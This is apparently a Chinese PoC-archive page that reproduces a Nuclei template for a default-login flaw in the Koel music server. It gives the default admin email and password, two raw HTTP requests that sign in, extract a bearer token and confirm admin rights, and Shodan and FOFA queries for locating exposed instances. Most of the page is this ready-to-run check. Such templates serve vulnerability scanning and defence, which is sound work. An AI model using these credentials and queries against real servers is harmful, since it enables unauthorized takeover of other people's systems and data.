---
title: 'koel-default-login: Koel - Default Login'
cve: ''
severity: 高危
type: ''
vendor: koel
product: koel
published: '2026-12-04'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/koel/koel-default-login.yaml
biupoc_url: https://poc.biu.life/ti/v8WhE24WhSV-ybHTFcs7Lii3gjRIta7ATDXiBC60WL2jcCnfP5UrpU5rYobcPj1eqbnEqCzLZGw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/koel/koel-default-login.yaml
---

# koel-default-login: Koel - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/v8WhE24WhSV-ybHTFcs7Lii3gjRIta7ATDXiBC60WL2jcCnfP5UrpU5rYobcPj1eqbnEqCzLZGw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：koel
- **收录日期**：2026-12-04
- **PoC 状态**：Public

## 描述

Koel contains a default login caused by koel:init creating the administrator admin@koel.dev with the password KoelIsCool on first start and never forcing a change, letting remote attackers sign in as admin and manage users, settings and the whole media library.

## PoC

```yaml
id: koel-default-login

info:
  name: Koel - Default Login
  author: s4e-io
  severity: high
  description: |
    Koel contains a default login caused by koel:init creating the administrator admin@koel.dev with the password KoelIsCool on first start and never forcing a change, letting remote attackers sign in as admin and manage users, settings and the whole media library.
  reference:
    - https://github.com/koel/docker#default-admin-account
    - https://github.com/koel/koel/blob/v9.15.0/app/Models/User.php
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 2
    vendor: koel
    product: koel
    shodan-query: http.html:"window.KOEL"
    fofa-query: body="window.KOEL" || title="Koel"
  tags: koel,default-login

variables:
  username: "admin@koel.dev"
  password: "KoelIsCool"

flow: http(1) && http(2)

http:
  - raw:
      - |
        POST /api/me HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"email":"{{username}}","password":"{{password}}"}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "token", "audio-token")'
          - 'contains(content_type, "json")'
        condition: and
        internal: true

    extractors:
      - type: json
        name: token
        part: body
        json:
          - '.token'
        internal: true

  - raw:
      - |
        GET /api/me HTTP/1.1
        Host: {{Hostname}}
        Authorization: Bearer {{token}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "admin@koel.dev", "is_admin")'
          - 'contains(content_type, "json")'
        condition: and
# digest: 490a0046304402204dc47e40826752506d72f64ea761afa941184b23bb5663f357ff5f42922fc06a022064e3ea0f0b3359abd63893014d92d57b5f9e6c5662034505461872e61e1f5db8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_koel-default-login-koel-default-login.yaml`](../../pocs/2026/2026_koel-default-login-koel-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/koel/koel-default-login.yaml
